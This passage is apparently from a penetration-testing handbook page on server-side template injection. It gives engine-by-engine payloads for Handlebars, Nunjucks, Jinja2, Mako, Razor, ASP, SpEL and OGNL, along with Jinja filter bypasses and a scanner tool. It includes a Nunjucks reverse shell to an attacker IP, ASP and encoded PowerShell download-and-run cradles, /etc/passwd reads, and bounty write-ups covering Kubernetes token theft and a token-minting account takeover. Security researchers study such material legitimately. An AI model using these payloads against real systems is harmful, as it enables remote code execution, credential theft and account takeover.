- [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#jade--codepen](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#jade--codepen)

---

## patTemplate (PHP)

> [patTemplate](https://github.com/wernerwa/pat-template) non-compiling PHP templating engine, that uses XML tags to divide a document into different parts

```xml
<patTemplate:tmpl name="page">
  This is the main page.
  <patTemplate:tmpl name="foo">
    It contains another template.
  </patTemplate:tmpl>
  <patTemplate:tmpl name="hello">
    Hello {NAME}.<br/>
  </patTemplate:tmpl>
</patTemplate:tmpl>
```

**More information**

- [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#pattemplate](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#pattemplate)

---

## Handlebars (NodeJS)

Path Traversal (more info [here](https://blog.shoebpatel.com/2021/01/23/The-Secret-Parameter-LFR-and-Potential-RCE-in-NodeJS-Apps/)).

```bash
curl -X 'POST' -H 'Content-Type: application/json' --data-binary $'{\"profile\":{"layout\": \"./../routes/index.js\"}}' 'http://ctf.shoebpatel.com:9090/'
```

- \= Error
- ${7\*7} = ${7\*7}
- Nothing

```java
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('whoami');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}

URLencoded:
%7B%7B%23with%20%22s%22%20as%20%7Cstring%7C%7D%7D%0D%0A%20%20%7B%7B%23with%20%22e%22%7D%7D%0D%0A%20%20%20%20%7B%7B%23with%20split%20as%20%7Cconslist%7C%7D%7D%0D%0A%20%20%20%20%20%20%7B%7Bthis%2Epop%7D%7D%0D%0A%20%20%20%20%20%20%7B%7Bthis%2Epush%20%28lookup%20string%2Esub%20%22constructor%22%29%7D%7D%0D%0A%20%20%20%20%20%20%7B%7Bthis%2Epop%7D%7D%0D%0A%20%20%20%20%20%20%7B%7B%23with%20string%2Esplit%20as%20%7Ccodelist%7C%7D%7D%0D%0A%20%20%20%20%20%20%20%20%7B%7Bthis%2Epop%7D%7D%0D%0A%20%20%20%20%20%20%20%20%7B%7Bthis%2Epush%20%22return%20require%28%27child%5Fprocess%27%29%2Eexec%28%27whoami%27%29%3B%22%7D%7D%0D%0A%20%20%20%20%20%20%20%20%7B%7Bthis%2Epop%7D%7D%0D%0A%20%20%20%20%20%20%20%20%7B%7B%23each%20conslist%7D%7D%0D%0A%20%20%20%20%20%20%20%20%20%20%7B%7B%23with%20%28string%2Esub%2Eapply%200%20codelist%29%7D%7D%0D%0A%20%20%20%20%20%20%20%20%20%20%20%20%7B%7Bthis%7D%7D%0D%0A%20%20%20%20%20%20%20%20%20%20%7B%7B%2Fwith%7D%7D%0D%0A%20%20%20%20%20%20%20%20%7B%7B%2Feach%7D%7D%0D%0A%20%20%20%20%20%20%7B%7B%2Fwith%7D%7D%0D%0A%20%20%20%20%7B%7B%2Fwith%7D%7D%0D%0A%20%20%7B%7B%2Fwith%7D%7D%0D%0A%7B%7B%2Fwith%7D%7D
```

**More information**

- [http://mahmoudsec.blogspot.com/2019/04/handlebars-template-injection-and-rce.html](http://mahmoudsec.blogspot.com/2019/04/handlebars-template-injection-and-rce.html)

---

## NUNJUCKS (NodeJS) <a href="#nunjucks" id="nunjucks"></a>

- \{{7\*7\}} = 49
- \{{foo\}} = No output
- \#{7\*7} = #{7\*7}
- \{{console.log(1)\}} = Error

```javascript
{
  {
    range.constructor(
      "return global.process.mainModule.require('child_process').execSync('tail /etc/passwd')"
    )()
  }
}
{
  {
    range.constructor(
      "return global.process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/10.10.14.11/6767 0>&1\"')"
    )()
  }
}
```

**More information**

- [http://disse.cting.org/2016/08/02/2016-08-02-sandbox-break-out-nunjucks-template-engine](http://disse.cting.org/2016/08/02/2016-08-02-sandbox-break-out-nunjucks-template-engine)

---

## NodeJS expression sandboxes (vm2 / isolated-vm)

Some workflow builders evaluate user-controlled expressions inside Node sandboxes (`vm2`, `isolated-vm`), yet the expression context still exposes `this.process.mainModule.require`. That lets an attacker load `child_process` and execute OS commands even when dedicated “Execute Command” nodes are disabled:

```javascript
={{ (function() {
  const require = this.process.mainModule.require;
  const execSync = require("child_process").execSync;
  return execSync("id").toString();
})() }}
```

---

## Other NodeJS

<figure><img src="../../images/image (1) (1).png" alt=""><figcaption><p><a href="https://miro.medium.com/v2/resize:fit:640/format:webp/1*J4gQBzN8Gbj0CkgSLLhigQ.jpeg">https://miro.medium.com/v2/resize:fit:640/format:webp/1*J4gQBzN8Gbj0CkgSLLhigQ.jpeg</a></p></figcaption></figure>

<figure><img src="../../images/image (1) (1) (1).png" alt=""><figcaption><p><a href="https://miro.medium.com/v2/resize:fit:640/format:webp/1*jj_-oBi3gZ6UNTvkBogA6Q.jpeg">https://miro.medium.com/v2/resize:fit:640/format:webp/1*jj_-oBi3gZ6UNTvkBogA6Q.jpeg</a></p></figcaption></figure>

- The same comparison documents additional Node.js template markers.

---

## Slim (Ruby)

- `{ 7 * 7 }`

```
{ %x|env| }
```

**More information**

- Slim uses the same Ruby SSTI payload collection cited for ERB above; adapt the delimiters to the Slim rendering context.

---

## Other Ruby

<figure><img src="../../images/image (4).png" alt=""><figcaption><p><a href="https://miro.medium.com/v2/resize:fit:640/format:webp/1*VeZvEGI6rBP_tH-V0TqAjQ.jpeg">https://miro.medium.com/v2/resize:fit:640/format:webp/1*VeZvEGI6rBP_tH-V0TqAjQ.jpeg</a></p></figcaption></figure>

<figure><img src="../../images/image (5).png" alt=""><figcaption><p><a href="https://miro.medium.com/v2/resize:fit:640/format:webp/1*m-iSloHPqRUriLOjpqpDgg.jpeg">https://miro.medium.com/v2/resize:fit:640/format:webp/1*m-iSloHPqRUriLOjpqpDgg.jpeg</a></p></figcaption></figure>

- Refer to the comparison for other Ruby engine behaviors and payload styles.

---

## Python

Check out the following page to learn tricks about **arbitrary command execution bypassing sandboxes** in python:

---

## Tornado (Python)

- `{{7*7}} = 49`
- `${7*7} = ${7*7}`
- `{{foobar}} = Error`
- `{{7*'7'}} = 7777777`

```python

{% import foobar %} = Error

{{os.system('whoami')}}
{{os.system('whoami')}}
```

**More information**

- [https://ajinabraham.com/blog/server-side-template-injection-in-tornado](https://ajinabraham.com/blog/server-side-template-injection-in-tornado)

---

## Jinja2 (Python)

[Official website](http://jinja.pocoo.org)

> Jinja2 is a full featured template engine for Python. It has full unicode support, an optional integrated sandboxed execution environment, widely used and BSD licensed.

- `{{7*7}} = Error`
- `${7*7} = ${7*7}`
- `{{foobar}} Nothing`
- `{{4*4}}[[5*5]]`
- `{{7*'7'}} = 7777777`
- `{{config}}`
- `{{config.items()}}`
- `{{settings.SECRET_KEY}}`
- `{{settings}}`
- `<div data-gb-custom-block data-tag="debug"></div>`

```python

{{settings.SECRET_KEY}}
{{4*4}}[[5*5]]
{{7*'7'}} would result in 7777777
```

**Jinja2 - Template format**

```python

  <ul>

    <li><a href="{{ user.url }}">{{ user.username }}</a></li>

  </ul>

```

[**RCE that does not depend on**](https://podalirius.net/en/articles/python-vulnerabilities-code-execution-in-jinja-templates/) `__builtins__`:

```python
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
{{ self._TemplateReference__context.joiner.__init__.__globals__.os.popen('id').read() }}
{{ self._TemplateReference__context.namespace.__init__.__globals__.os.popen('id').read() }}
```

---

## Mako (Python)

```python
<%
import os
x=os.popen('id').read()
%>
${x}
```

**More information**

- [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#mako](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#mako)

---

## Other Python

<figure><img src="../../images/image (2) (1).png" alt=""><figcaption><p><a href="https://miro.medium.com/v2/resize:fit:640/format:webp/1*3RO051EgizbEer-mdHD8Kg.jpeg">https://miro.medium.com/v2/resize:fit:640/format:webp/1*3RO051EgizbEer-mdHD8Kg.jpeg</a></p></figcaption></figure>

<figure><img src="../../images/image (3) (1).png" alt=""><figcaption><p><a href="https://miro.medium.com/v2/resize:fit:640/format:webp/1*GY1Tij_oecuDt4EqINNAwg.jpeg">https://miro.medium.com/v2/resize:fit:640/format:webp/1*GY1Tij_oecuDt4EqINNAwg.jpeg</a></p></figcaption></figure>

- Additional Python template engines are summarized in the cross-engine comparison.

---

## Razor (.Net)

- `@(2+2) <= Success`
- `@() <= Success`
- `@("{{code}}") <= Success`
- `@ <=Success`
- `@{} <= ERROR!`
- `@{ <= ERROR!`
- `@(1+2)`
- `@( //C#Code )`
- `@System.Diagnostics.Process.Start("cmd.exe","/c echo RCE > C:/Windows/Tasks/test.txt");`
- `@System.Diagnostics.Process.Start("cmd.exe","/c powershell.exe -enc IABpAHcAcgAgAC0AdQByAGkAIABoAHQAdABwADoALwAvADEAOQAyAC4AMQA2ADgALgAyAC4AMQAxADEALwB0AGUAcwB0AG0AZQB0ADYANAAuAGUAeABlACAALQBPAHUAdABGAGkAbABlACAAQwA6AFwAVwBpAG4AZABvAHcAcwBcAFQAYQBzAGsAcwBcAHQAZQBzAHQAbQBlAHQANgA0AC4AZQB4AGUAOwAgAEMAOgBcAFcAaQBuAGQAbwB3AHMAXABUAGEAcwBrAHMAXAB0AGUAcwB0AG0AZQB0ADYANAAuAGUAeABlAA==");`

The .NET `System.Diagnostics.Process.Start` method can be used to start any process on the server and thus create a webshell. You can find a vulnerable webapp example in [https://github.com/cnotin/RazorVulnerableApp](https://github.com/cnotin/RazorVulnerableApp)

**More information**

- [https://clement.notin.org/blog/2020/04/15/Server-Side-Template-Injection-(SSTI)-in-ASP.NET-Razor/](<https://clement.notin.org/blog/2020/04/15/Server-Side-Template-Injection-(SSTI)-in-ASP.NET-Razor/>)
- [https://www.schtech.co.uk/razor-pages-ssti-rce/](https://www.schtech.co.uk/razor-pages-ssti-rce/)

---

## ASP

- `<%= 7*7 %>` = 49
- `<%= "foo" %>` = foo
- `<%= foo %>` = Nothing
- `<%= response.write(date()) %>` = \<Date>

```xml
<%= CreateObject("Wscript.Shell").exec("powershell IEX(New-Object Net.WebClient).downloadString('http://10.10.14.11:8000/shell.ps1')").StdOut.ReadAll() %>
```

**More Information**

- [https://www.w3schools.com/asp/asp_examples.asp](https://www.w3schools.com/asp/asp_examples.asp)

---

## Mojolicious (Perl)

Even if it's perl it uses tags like ERB in Ruby.

- `<%= 7*7 %> = 49`
- `<%= foobar %> = Error`

```
<%= perl code %>
<% perl code %>
```

---

## SSTI in GO

In Go's template engine, confirmation of its usage can be done with specific payloads:

- `{{ . }}`: Reveals the data structure input. For instance, if an object with a `Password` attribute is passed, `{{ .Password }}` could expose it.
- `{{printf "%s" "ssti" }}`: Expected to display the string "ssti".
- `{{html "ssti"}}`, `{{js "ssti"}}`: These payloads should return "ssti" without appending "html" or "js". Further directives can be explored in the Go documentation [here](https://golang.org/pkg/text/template).

<figure><img src="../../images/image (8).png" alt="" width="375"><figcaption><p><a href="https://miro.medium.com/v2/resize:fit:1100/format:webp/1*rWpWndkQ7R6FycrgZm4h2A.jpeg">https://miro.medium.com/v2/resize:fit:1100/format:webp/1*rWpWndkQ7R6FycrgZm4h2A.jpeg</a></p></figcaption></figure>

**XSS Exploitation**

With the `text/template` package, XSS can be straightforward by inserting the payload directly. Contrastingly, the `html/template` package encodes the response to prevent this (e.g., `{{"<script>alert(1)</script>"}}` results in `&lt;script&gt;alert(1)&lt;/script&gt;`). Nonetheless, template definition and invocation in Go can bypass this encoding: \{{define "T1"\}}alert(1)\{{end\}} \{{template "T1"\}}

vbnet Copy code

**RCE Exploitation**

RCE exploitation differs significantly between `html/template` and `text/template`. The `text/template` module allows calling any public function directly (using the “call” value), which is not permitted in `html/template`. Documentation for these modules is available [here for html/template](https://golang.org/pkg/html/template/) and [here for text/template](https://golang.org/pkg/text/template/).

For RCE via SSTI in Go, object methods can be invoked. For example, if the provided object has a `System` method executing commands, it can be exploited like `{{ .System "ls" }}`. Accessing the source code is usually necessary to exploit this, as in the given example:

```go
func (p Person) Secret (test string) string {
	out, _ := exec.Command(test).CombinedOutput()
	return string(out)
}
```

**More information**

- [https://blog.takemyhand.xyz/2020/06/ssti-breaking-gos-template-engine-to](https://blog.takemyhand.xyz/2020/06/ssti-breaking-gos-template-engine-to)
- [https://www.onsecurity.io/blog/go-ssti-method-research/](https://www.onsecurity.io/blog/go-ssti-method-research/)

---

## LESS (CSS Preprocessor)

When user-controlled template data reaches a LESS compilation step, LESS variables, mixins, functions, and `@import` rules become an additional injection surface. In particular, `@import (inline)` can retrieve attacker-selected content during compilation and embed the fetched response in the resulting CSS.


../xs-search/css-injection/less-code-injection.md
{{/ref}}

---

## More Exploits

Once the template engine is identified, use an engine-specific exploitation workflow: enumerate exposed objects, look for dangerous methods or filters, and only then build the final payload. Check the rest of [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection) for more exploits. You can also find interesting tag information in [https://github.com/DiogoMRSilva/websitesVulnerableToSSTI](https://github.com/DiogoMRSilva/websitesVulnerableToSSTI).

---

## BlackHat PDF

{{#file}}
EN-Server-Side-Template-Injection-RCE-For-The-Modern-Web-App-BlackHat-15 (1).pdf
{{#endfile}}

---

## Related Help

If you think it could be useful, read:

- [Flask tricks](../../network-services-pentesting/pentesting-web/flask.md)
- [Python magic functions](https://github.com/carlospolop/hacktricks/blob/master/pentesting-web/ssti-server-side-template-injection/broken-reference/README.md)

---

## Basic Example

(You can find another interesting tutorial about EL in [https://pentest-tools.com/?utm_term=jul2024&utm_medium=link&utm_source=hacktricks&utm_campaign=sponsblog/exploiting-ognl-injection-in-apache-struts/](https://pentest-tools.com/?utm_term=jul2024&utm_medium=link&utm_source=hacktricks&utm_campaign=sponsblog/exploiting-ognl-injection-in-apache-struts/))

Download from the [**Maven**](https://mvnrepository.com) repository the jar files:

- `commons-lang3-3.9.jar`
- `spring-core-5.2.1.RELEASE.jar`
- `commons-logging-1.2.jar`
- `spring-expression-5.2.1.RELEASE.jar`

And create a the following `Main.java` file:

```java
import org.springframework.expression.Expression;
import org.springframework.expression.ExpressionParser;
import org.springframework.expression.spel.standard.SpelExpressionParser;

public class Main {
    public static ExpressionParser PARSER;

    public static void main(String[] args) throws Exception {
        PARSER = new SpelExpressionParser();

        System.out.println("Enter a String to evaluate:");
        java.io.BufferedReader stdin = new java.io.BufferedReader(new java.io.InputStreamReader(System.in));
        String input = stdin.readLine();
        Expression exp = PARSER.parseExpression(input);
        String result = exp.getValue().toString();
        System.out.println(result);
    }
}
```

Next compile the code (if you don't have `javac` installed, install `sudo apt install default-jdk`):

```java
javac -cp commons-lang3-3.9.jar:spring-core-5.2.1.RELEASE.jar:spring-expression-5.2.1.RELEASE.jar:commons-lang3-3.9.jar:commons-logging-1.2.jar:. Main.java
```

Execute the application with:

```java
java -cp commons-lang3-3.9.jar:spring-core-5.2.1.RELEASE.jar:spring-expression-5.2.1.RELEASE.jar:commons-lang3-3.9.jar:commons-logging-1.2.jar:. Main
Enter a String to evaluate:
{5*5}
[25]
```

Note how in the previous example the term `{5*5}` was **evaluated**.

---

## **CVE Based Tutorial**

Check it in **this post:** [**https://xvnpw.medium.com/hacking-spel-part-1-d2ff2825f62a**](https://xvnpw.medium.com/hacking-spel-part-1-d2ff2825f62a)

---

## Payloads — Detection

- Burp detection

```bash
gk6q${"zkz".toString().replace("k", "x")}doap2
#The value returned was "igk6qzxzdoap2", indicating of the execution of the expression.
```

- J2EE detection

```bash
#J2EEScan Detection vector (substitute the content of the response body with the content of the "INJPARAM" parameter concatenated with a sum of integer):
https://www.example.url/?vulnerableParameter=PRE-${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23kzxs%3d%40org.apache.struts2.ServletActionContext%40getResponse().getWriter()%2c%23kzxs.print(%23parameters.INJPARAM[0])%2c%23kzxs.print(new%20java.lang.Integer(829%2b9))%2c%23kzxs.close(),1%3f%23xx%3a%23request.toString}-POST&INJPARAM=HOOK_VAL
```

- Sleep 10 secs

```bash
#Blind detection vector (sleep during 10 seconds)
https://www.example.url/?vulnerableParameter=${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23kzxs%3d%40java.lang.Thread%40sleep(10000)%2c1%3f%23xx%3a%23request.toString}
```

---

## Payloads — Remote File Inclusion

```bash
https://www.example.url/?vulnerableParameter=${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23wwww=new%20java.io.File(%23parameters.INJPARAM[0]),%23pppp=new%20java.io.FileInputStream(%23wwww),%23qqqq=new%20java.lang.Long(%23wwww.length()),%23tttt=new%20byte[%23qqqq.intValue()],%23llll=%23pppp.read(%23tttt),%23pppp.close(),%23kzxs%3d%40org.apache.struts2.ServletActionContext%40getResponse().getWriter()%2c%23kzxs.print(new+java.lang.String(%23tttt))%2c%23kzxs.close(),1%3f%23xx%3a%23request.toString}&INJPARAM=%2fetc%2fpasswd
```

---

## Payloads — Directory Listing

```bash
https://www.example.url/?vulnerableParameter=${%23_memberAccess%3d%40ognl.OgnlContext%40DEFAULT_MEMBER_ACCESS,%23wwww=new%20java.io.File(%23parameters.INJPARAM[0]),%23pppp=%23wwww.listFiles(),%23qqqq=@java.util.Arrays@toString(%23pppp),%23kzxs%3d%40org.apache.struts2.ServletActionContext%40getResponse().getWriter()%2c%23kzxs.print(%23qqqq)%2c%23kzxs.close(),1%3f%23xx%3a%23request.toString}&INJPARAM=..
```

---

## Payloads — RCE

- Basic RCE **explanation**

```bash
#Check the method getRuntime is there
{"".getClass().forName("java.lang.Runtime").getMethods()[6].toString()}
[public static java.lang.Runtime java.lang.Runtime.getRuntime()]

#Execute command (you won't see the command output in the console)
{"".getClass().forName("java.lang.Runtime").getRuntime().exec("curl http://127.0.0.1:8000")}
[Process[pid=10892, exitValue=0]]

#Execute command bypassing "getClass"
#{""["class"].forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("curl <instance>.burpcollaborator.net")}
```

---

## Inspecting the environment

- `applicationScope` - global application variables
- `requestScope` - request variables
- `initParam` - application initialization variables
- `sessionScope` - session variables
- `param.X` - param value where X is the name of a http parameter

You will need to cast this variables to String like:

```bash
${sessionScope.toString()}
```

#### Authorization bypass example

```bash
${pageContext.request.getSession().setAttribute("admin", true)}
```

The application can also use custom variables like:

```bash
${user}
${password}
${employee.FirstName}
```

---

## WAF Bypass

Check [https://h1pmnh.github.io/post/writeup_spring_el_waf_bypass/](https://h1pmnh.github.io/post/writeup_spring_el_waf_bypass/)

Generic SSTI scanners and payload collections can complement the manual EL probes above, but their results still need to be matched to the actual expression engine and application context.

---

## **Misc** — **Debug Statement**

If the Debug Extension is enabled, a `debug` tag will be available to dump the current context as well as the available filters and tests. This is useful to see what’s available to use in the template without setting up a debugger.

```python
<pre>

</pre>
```

Source: [https://jinja.palletsprojects.com/en/2.11.x/templates/#debug-statement](https://jinja.palletsprojects.com/en/2.11.x/templates/#debug-statement)

---

## **Misc** — **Dump all config variables**

```python
{{ config }} #In these object you can find all the configured env variables

    <dt>{{ key|e }}</dt>
    <dd>{{ value|e }}</dd>

```

---

## **Jinja Injection** — Accessing Global Objects

For example, in the code `render_template("hello.html", username=username, email=email)` the objects username and email **come from the non-sanboxed python env** and will be **accessible** inside the **sandboxed env.**\
Moreover, there are other objects that will be **always accessible from the sandboxed env**, these are:

```
[]
''
()
dict
config
request
```

---

## **Jinja Injection** — Recovering \<class 'object'>

Then, from these objects we need to get to the class: **`<class 'object'>`** in order to try to **recover** defined **classes**. This is because from this object we can call the **`__subclasses__`** method and **access all the classes from the non-sandboxed** python env.

In order to access that **object class**, you need to **access a class object** and then access either **`__base__`**, **`__mro__()[-1]`** or `.`**`mro()[-1]`**. And then, **after** reaching this **object class** we **call** **`__subclasses__()`**.

Check these examples:

```python
```

---

## "dict" used as example from the previous list:

dict.__base__
dict["__base__"]
dict.mro()[-1]
dict.__mro__[-1]
(dict|attr("__mro__"))[-1]
(dict|attr("\x5f\x5fmro\x5f\x5f"))[-1]

---

## RCE Escaping

**Having recovered** `<class 'object'>` and called `__subclasses__` we can now use those classes to read and write files and exec code.

The call to `__subclasses__` has given us the opportunity to **access hundreds of new functions**, we will be happy just by accessing the **file class** to **read/write files** or any class with access to a class that **allows to execute commands** (like `os`).

**Read/Write remote file**

```python
```

---

## Passing the cmd line ?cmd=id, Without " and '

{{ dict.mro()[-1].__subclasses__()[276](request.args.cmd,shell=True,stdout=-1).communicate()[0].strip() }}

```
```

---

## Passing the cmd line ?cmd=id, Without " and ' — Payloads with `{% ... %}`

Sometimes `{{ ... }}` is blocked, sanitized or the injection lands inside a statement-friendly context. In those cases you can still abuse Jinja statement tags such as `{% with %}`, `{% if %}`, `{% for %}`, `{% set %}` and, in newer versions, `{% print %}` to execute code, leak data through the block body, or trigger blind side effects.

```python
```

---

## Filter bypasses

#### Common bypasses

These bypass will allow us to **access** the **attributes** of the objects **without using some chars**.\
Some of these bypasses appeared in the preceding examples; the following list summarizes them:

```bash
```

---

## Basic ones

request.__class__
request["__class__"]
request['\x5f\x5fclass\x5f\x5f']
request|attr("__class__")
request|attr(["_"*2, "class", "_"*2]|join) # Join trick

---

## Using request object options

request|attr(request.headers.c) #Send a header like "c: __class__" (any trick using get params can be used with headers also)
request|attr(request.args.c) #Send a param like "?c=__class__
request|attr(request.query_string[2:16].decode() #Send a param like "?c=__class__
request|attr([request.args.usc*2,request.args.class,request.args.usc*2]|join) # Join list to string
http://localhost:5000/?c={{request|attr(request.args.f|format(request.args.a,request.args.a,request.args.a,request.args.a))}}&f=%s%sclass%s%s&a=_ #Formatting the string from get params

---

## Lists without "[" and "]"

http://localhost:5000/?c={{request|attr(request.args.getlist(request.args.l)|join)}}&l=a&a=_&a=_&a=class&a=_&a=_

---

## Without several chars

Without **`{{`** **`.`** **`[`** **`]`** **`}}`** **`_`**

```python

{%with a=request|attr("application")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('ls${IFS}-l')|attr('read')()%}{%print(a)%}{%endwith%}

```

---

## Jinja Injection without **\<class 'object'>**

From the [**global objects**](jinja2-ssti.md#accessing-global-objects) there is another way to get to **RCE without using that class.**\
If you manage to get to any **function** from those globals objects, you will be able to access **`__globals__.__builtins__`** and from there the **RCE** is very **simple**.

You can **find functions** from the objects **`request`**, **`config`** and any **other** interesting **global object** you have access to with:

```bash
{{ request.__class__.__dict__ }}
- application
- _load_form_data
- on_json_loading_failed

{{ config.__class__.__dict__ }}
- __init__
- from_envvar
- from_pyfile
- from_object
- from_file
- from_json
- from_mapping
- get_namespace
- __repr__
```

---

## with this function you don't need to access the builtins

{{ config.__class__.from_envvar.__globals__.import_string("os").popen("ls").read() }}

---

## Fuzzing WAF bypass

**Fenjing** [https://github.com/Marven11/Fenjing](https://github.com/Marven11/Fenjing) is a tool that its specialized on CTFs but can be also useful to bruteforce invalid params on a real scenario. The tool just spray words and queries to detect filters, searching for bypasses, and also provide a interactive console.

English-Chinese Google translation

```
webui:
As the name suggests, web UI
Default port 11451

scan: scan the entire website
Extract all forms from the website based on the form element and attack them
After the scan is successful, a simulated terminal will be provided or the given command will be executed.
Example:python -m fenjing scan --url 'http://xxx/'

crack: Attack a specific form
You need to specify the form's url, action (GET or POST) and all fields (such as 'name')
After a successful attack, a simulated terminal will also be provided or a given command will be executed.
Example:python -m fenjing crack --url 'http://xxx/' --method GET --inputs name

crack-path: attack a specific path
Attack http://xxx.xxx/hello/<payload>the vulnerabilities that exist in a certain path (such as
The parameters are roughly the same as crack, but you only need to provide the corresponding path
Example:python -m fenjing crack-path --url 'http://xxx/hello/'

crack-request: Read a request file for attack
Read the request in the file, PAYLOADreplace it with the actual payload and submit it
The request will be urlencoded by default according to the HTTP format, which can be --urlencode-payload 0turned off.
```

---

## References

- [1] [Jinja - Template Designer Documentation](https://jinja.palletsprojects.com/en/stable/templates/)
- [2] [PayloadsAllTheThings - Server Side Template Injection (Jinja2)](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#jinja2)
- [3] [Chivato - Jinja2 SSTI notes](https://hackmd.io/@Chivato/HyWsJ31dI)
- [4] [@SecGus tweet on Jinja2 SSTI without special characters](
- [5] [attr trick to bypass blacklisted chars in here](../../generic-methodologies-and-resources/python/bypass-python-sandboxes/index.html#python3)
- [6] [Jinja Template Designer Documentation - Debug Statement](https://jinja.palletsprojects.com/en/2.11.x/templates/#debug-statement)

{{#include ../../banners/hacktricks-training.md}}

---

## A Groovy parser error in any input is a code-execution tell - and name-blacklist sandboxes fall to ClassLoader.parseClass

A Gremlin-based graph-search feature returned `Unexpected character: '` for weird input - a GROOVY parser error, not a JSON validation or application-defined message: the server was evaluating the parameter as Groovy code. Confirm with arithmetic first (`1+1` behaving like code). The feature was sandboxed with a name-based blacklist (System/Runtime blocked by name), but `getClass().classLoader.parseClass('class X { ... }').newInstance().run()` compiles a fresh class at runtime whose bytecode call chain the AST analyzer never checks (the parseClass payload family is referenced at the humanativaspa tip in this file). Post-escape pivots in containerized deployments: read /etc/passwd, System.getenv() (Kubernetes/service secrets injected as env vars), and the K8s service-account token under /var/run/secrets/kubernetes.io/serviceaccount/. Outcome calibration: $650 - per-customer sandboxing and egress controls reduced the blast radius but the escape still paid. Battery: (1) treat ANY parser error from an unexpected language (Groovy, OGNL, SpEL, MVEL, Elasticsearch script) in search/query/filter/expression fields as an evaluation tell; (2) when a sandbox blocks by NAME, pivot to classloader/reflection compilation paths the name check never sees; (3) after RCE in a container, env vars and the service-account token are the immediate pivots.

> Source: https://0x1git.medium.com/groovy-sandbox-escape-reading-files-via-classloader-650-bounty-story-8183ef9a332c

---

## SSTI pivoted from failed RCE to account takeover - dump {{_context|json_encode}} first (the raw DB row behind the clean API object carries password hash, salt, and login_token), aim the stored template at any victim via the email-preview ref_id, and mint the login_token with the public reset form before the victim ever opens the email

$1,000 (program max), CVSS 8.5, on a subscription billing platform with two separate login systems: company staff (admin panel - the free trial signup is PUBLIC, no invite, full settings access straight away) and the companies' customers (a separate customer portal login with its own credentials). Company staff configure the emails the platform sends to customers (invoice, receipt, payment reminder) in a template editor - and the DEFAULT wording already ships with {% if %}...{% endif %} and {{invoice.balance|number_format(2)}}: Twig markers in plain sight (read the shipped defaults before fuzzing anything; the engine identifies itself). THE SILENT-200 TRAP (nearly killed the lead): the invoice-number-format field returned HTTP 200 success four times while storing NOTHING - reloading the settings page showed the field unchanged; the app silently discarded the input and replied 200 regardless. 'A success response can't tell "saved and printed as-is" apart from "never saved." Only reloading and re-reading the saved value can.' Four fake successes would have written off the whole feature (that particular field was genuinely safe - it only accepts six fixed placeholders - but the EMAIL editor was not). THE TWO-REQUEST SPLIT (inject once, aim anywhere): Request A stores the expression in the email template subject line (POST /.../settings/messages/save with message[message_subject]={{ ... }}) - nothing happens yet, the expression just sits in the template. Request B is the email PREVIEW (GET /.../customer/email?ref_id=1000) which builds the email server-side and shows the finished result before anything is sent - and to fill the placeholders it loads the record of whichever customer owns that invoice. 'Request A decides what the template does; ref_id in Request B decides whose information it does it to.' Change one number in the preview URL to aim the same expression at a different customer. PROOF LADDER: {{7*7}} -> 49 proves little (even a locked-down engine may do arithmetic); constant("PHP_VERSION") -> 8.2.28 proves genuine evaluation inside the actual application (the vendor's sandbox was switched ON but not configured to block constant() - 'a half-finished control looks exactly like a working one until somebody asks it the right question'). THE RCE NEGATIVE (do this honestly before pivoting): three rounds attempting code execution, ~200 function names across all 25 values the template could see - nothing callable, every value plain data. Clean negative, zero dollars. 'Reading can beat executing. Code execution is the reflex, and it's often the hardest thing a template injection can actually do.' THE PIVOT: {{_context|json_encode}} - Twig's name for everything the template can currently see - returned ~20 KB of internal data containing users[0]: the customer portal account belonging to the previewed invoice's owner, as the RAW DATABASE ROW with every column included (not the tidy version the app shows elsewhere). Three columns requested: saas_password (the hash), saas_salt, login_token. ROOT-CAUSE FRAMING (hard to argue with): 'The platform's own API returns a user object with no password hash, no salt, and no login token - those fields aren't included at all. So the app already knows exactly which fields are secret. It applies that knowledge in the API and forgets it in the template.' THE FULL CHAIN: (1) a login token only exists in the database after something creates one - the PUBLIC password-reset form (logged out, no account needed) writes a fresh login_token into the customer's row and emails them a link containing it; it does NOT change their password, and the token stays valid until somebody uses it ('no race against the email - they weren't expecting it in the first place'); (2) the attacker (a company admin, who can see their own customers' email addresses and invoice numbers right in the admin panel) submits the reset for the victim's email; (3) preview the victim's invoice (ref_id) with the injected {{users[0].login_token}} in the saved subject line; (4) the preview screen prints the live token in plain text; (5) GET /.../logintoken/<token> in a clean browser, no cookies - logged into the customer's portal (verified end-to-end, then re-run against a second customer to prove it wasn't a fluke). The victim's password keeps working (hash identical afterwards) - nothing on their side breaks, so nothing looks wrong. Honest scoping stated by the author: not RCE (nothing callable - proven rather than assumed), not cross-company (templates belong to one company, so every reachable account was a customer of the attacker's own trial company - state this impact boundary honestly), and not invisible (the customer receives a password-reset email they never asked for). Battery: (1) on any template editor (email templates, PDF/document templates, page builders, 